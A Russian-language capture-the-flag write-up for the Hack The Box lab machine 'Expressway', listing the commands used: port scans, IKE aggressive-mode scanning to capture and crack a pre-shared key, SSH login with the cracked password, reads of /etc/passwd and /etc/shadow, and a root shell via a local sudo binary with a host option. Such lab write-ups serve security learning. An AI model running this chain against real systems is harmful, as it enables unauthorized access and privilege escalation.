### Общая информация
- Машина: Expressway
- Платформа: Linux
- Сложность: Easy
- IP машины: 10.10.11.87
- Локальный IP: 10.10.14.156


### Шаг 1. Разведка

<span style="color:blue">TCP-сканирование</span>
`nmap -sC -sV 10.10.11.87`

Выявлен порт 22 (SSH), без видимых уязвимостей

<span style="color:blue">UDP-сканирование найденного порта</span>
`sudo nmap -sU -p 22 10.10.11.87`

Получена информация о версии ОС и SSH
`OpenSSH 10.0p2 Debian 8`

<span style="color:blue">Попытка подключения по SSH с логином anonymous</span>
`ssh 10.10.11.87 -l anonymous`

Без результатов, стоит пароль

<span style="color:blue">Поиск уязвимостей при помощи скрипта vuln</span>
`nmap -p 22 --script vuln 10.10.11.87`

Уязвимости не обнаружены

<span style="color:blue">Поиск уязвимостей версии OpenSSH</span>
`searchsploit "OpenSSH 10.0"`

Уязвимости не обнаружены

XXXXXX

<span style="color:blue">UDP-сканирование</span>
`sudo nmap -sU 10.10.11.87`

Найден порт 
- 500/udp  open          isakmp

<span style="color:blue">Агрессивный скан найденного порта</span>
`ike-scan -A 10.10.11.87`

Получен логин пользователя
ike@expressway.htb

<span style="color:blue">Продолжение сканирования с известным логином</span>
`sudo ike-scan --id=ike@expressway.htb -A -P 10.10.11.87 > test.psk`

[Файл test.psk](test.psk)

<span style="color:blue">Подбор пароля по имеющемуся PSK</span>
`psk-crack -d /usr/share/wordlists/rockyou.txt test.psk`

Получен пароль - freakingrockstarontheroad

<span style="color:blue">Вход по SSH</span>

`ssh 10.10.11.87 -l ike`

Вход выполнен успешно

<span style="color:blue">Просмотр привелегий пользователей</span>
`cat /etc/passwd`

root:x:0:0:root:/root:/bin/bash

<span style="color:blue">Просмотр хэш</span>
`cat /etc/shadow`

Нет доступа

<span style="color:blue">Просмотр логов</span>
`cat /var/log/squid/access.log.1`

Найден
TCP_DENIED/403 3807 GET http://offramp.expressway.htb - HIER_NONE/- text/html

<span style="color:blue">Смотрим расположение sudo</span>
`find /usr -name sudo`

Находим /usr/local/bin/sudo
К этому пути есть доступ



/usr/local/bin/sudo -h offramp.expressway.htb /bin/bash

